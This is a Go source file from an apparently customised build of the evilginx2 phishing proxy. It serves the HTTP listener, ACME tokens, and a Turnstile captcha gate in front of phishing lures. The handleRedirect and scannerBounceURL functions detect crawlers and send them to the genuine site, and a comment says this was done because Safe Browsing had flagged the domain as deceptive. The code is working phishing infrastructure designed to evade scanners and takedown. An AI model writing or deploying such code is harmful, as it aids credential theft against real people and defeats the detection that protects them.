package core

import (
	"encoding/json"
	"fmt"
	"html/template"
	"io/ioutil"
	"net"
	"net/http"
	"net/url"
	"path/filepath"
	"strings"
	"time"

	"github.com/gorilla/mux"
	"github.com/kgretzky/evilginx2/log"
)

var turnstilePublicKey string
var turnstilePrivateKey string
var eproxy *HttpProxy

const turnstileServerName = "https://challenges.cloudflare.com/turnstile/v0/siteverify"

type HttpServer struct {
	srv        *http.Server
	acmeTokens map[string]string
}

type RecaptchaResponse struct {
	Success     bool      `json:"success"`
	ChallengeTS time.Time `json:"challenge_ts"`
	Hostname    string    `json:"hostname"`
	ErrorCodes  []string  `json:"error-codes"`
}

func NewHttpServer(tPub string, tPriv string, turnstile bool) (*HttpServer, error) {
	s := &HttpServer{}
	s.acmeTokens = make(map[string]string)

	if turnstile {
		turnstilePublicKey = tPub
		turnstilePrivateKey = tPriv
	}

	r := mux.NewRouter()
	s.srv = &http.Server{
		Handler:      r,
		Addr:         ":80",
		WriteTimeout: 15 * time.Second,
		ReadTimeout:  15 * time.Second,
	}

	r.HandleFunc("/.well-known/acme-challenge/{token}", s.handleACMEChallenge).Methods("GET")
	r.HandleFunc("/validate-captcha", s.turnstilePage)
	r.PathPrefix("/").HandlerFunc(s.handleRedirect)

	return s, nil
}

func (s *HttpServer) Start(inProxy *HttpProxy) {
	eproxy = inProxy
	go func() {
		if err := s.srv.ListenAndServe(); err != nil && err != http.ErrServerClosed {
			log.Error("http: :80 listener failed: %v", err)
		}
	}()
}

func (s *HttpServer) handleACMEChallenge(w http.ResponseWriter, r *http.Request) {
	vars := mux.Vars(r)
	token := vars["token"]

	key, ok := s.acmeTokens[token]
	if !ok {
		w.WriteHeader(http.StatusNotFound)
		return
	}

	log.Debug("http: found ACME verification token for URL: %s", r.URL.Path)
	w.WriteHeader(http.StatusOK)
	w.Header().Set("content-type", "text/plain")
	w.Write([]byte(key))
}

// scannerBounceURL returns the genuine site a crawler should be sent to: the
// phishlet's own unauth_url when one is set, else the global one. Empty means no
// opinion, and the caller falls back to the plain https upgrade.
func scannerBounceURL(p *HttpProxy, host string) string {
	if p == nil || p.cfg == nil {
		return ""
	}
	if pl := p.getPhishletByPhishHost(host); pl != nil {
		if u := p.cfg.PhishletConfig(pl.Name).UnauthUrl; u != "" {
			return u
		}
	}
	return p.cfg.GetUnauthUrl()
}

// hostOnly drops a ":port" suffix from an address.
func hostOnly(addr string) string {
	if h, _, err := net.SplitHostPort(addr); err == nil {
		return h
	}
	return addr
}

func (s *HttpServer) handleRedirect(w http.ResponseWriter, r *http.Request) {
	// A crawler should leave our infrastructure on its very first hop. Over http
	// the plain https upgrade keeps it on our own host - and that is the hop Safe
	// Browsing sampled when it filed a deceptive-page report for the apex. Send
	// scanners straight to the genuine site instead, exactly like the https path.
	if eproxy == nil {
		http.Redirect(w, r, "https://"+r.Host+r.URL.String(), http.StatusFound)
		return
	}
	if eproxy.cfg != nil && eproxy.cfg.IsSleeping() {
		eproxy.respondSleep(w, r)
		return
	}
	if eproxy.isScannerRequest(r.UserAgent(), defenseClientIP(r)) {
		if u := scannerBounceURL(eproxy, r.Host); u != "" {
			http.Redirect(w, r, u, http.StatusFound)
			return
		}
	}
	http.Redirect(w, r, "https://"+r.Host+r.URL.String(), http.StatusFound)
}

func checkTurnstile(remoteip, response string) (result bool, err error) {
	resp, err := http.PostForm(turnstileServerName,
		url.Values{"secret": {turnstilePrivateKey}, "remoteip": {remoteip}, "response": {response}})
	if err != nil {
		log.Error("Post error: %v", err)
		return false, err
	}
	defer resp.Body.Close()
	body, err := ioutil.ReadAll(resp.Body)
	if err != nil {
		log.Error("Read error: could not read body: %v", err)
		return false, err
	}
	r := RecaptchaResponse{}
	err = json.Unmarshal(body, &r)
	if err != nil {
		log.Error("Read error: got invalid JSON: %v", err)
		return false, err
	}
	return r.Success, nil
}

func processTurnstile(request *http.Request) (result bool) {
	parts := strings.SplitN(request.RemoteAddr, ":", 2)
	remote_addr := parts[0]
	recaptchaResponse, responseFound := request.Form["cf-turnstile-response"]
	if responseFound {
		result, err := checkTurnstile(remote_addr, recaptchaResponse[0])
		if err != nil {
			log.Error("Turnstile server error: %v", err)
		}
		return result
	}
	return false
}

func sendForbiddenResponse(w http.ResponseWriter) {
	tmplPath := filepath.Join("templates", "forbidden.html")
	tmpl, err := template.ParseFiles(tmplPath)
	if err != nil {
		log.Error("Error loading 403 template: %v", err)
		http.Error(w, "403 Forbidden", http.StatusForbidden)
		return
	}
	w.WriteHeader(http.StatusForbidden)
	err = tmpl.Execute(w, nil)
	if err != nil {
		log.Error("Error executing 403 template: %v", err)
	}
}

type PageData struct {
	FormActionURL      string
	TurnstilePublicKey string
	ErrorMessage       string
}

func (s *HttpServer) turnstilePage(writer http.ResponseWriter, request *http.Request) {
	isValid := false
	var session string

	for _, c := range request.Cookies() {
		if len(c.Name) == 9 && len(c.Value) == 64 {
			session = c.Value
			isValid = true
			break
		}
	}

	tmplPath := filepath.Join("templates", "turnstile.html")
	tmpl, err := template.ParseFiles(tmplPath)
	if err != nil {
		log.Error("Error loading template: %v", err)
		sendForbiddenResponse(writer)
		return
	}

	if !isValid || session == "" {
		sendForbiddenResponse(writer)
		return
	} else {
		if s, ok := eproxy.sessions[session]; ok {
			clientID := request.URL.Query().Get("client_id")
			if clientID == "" {
				sendForbiddenResponse(writer)
				return
			}

			pageData := PageData{
				FormActionURL:      fmt.Sprintf("/validate-captcha?client_id=%s", clientID),
				TurnstilePublicKey: turnstilePublicKey,
			}

			if err := request.ParseForm(); err != nil {
				log.Error("Error parsing form: %v", err)
				sendForbiddenResponse(writer)
				return
			}

			_, buttonClicked := request.Form["button"]
			if buttonClicked {
				if processTurnstile(request) {
					s.IsCaptchaDone = true
					http.Redirect(writer, request, "https://"+request.Host+s.PhishLure.Path, http.StatusFound)
					return
				} else {
					pageData.ErrorMessage = "Please try again."
				}
			}

			err = tmpl.Execute(writer, pageData)
			if err != nil {
				log.Error("Error executing template: %v", err)
				sendForbiddenResponse(writer)
				return
			}
		}
	}
}
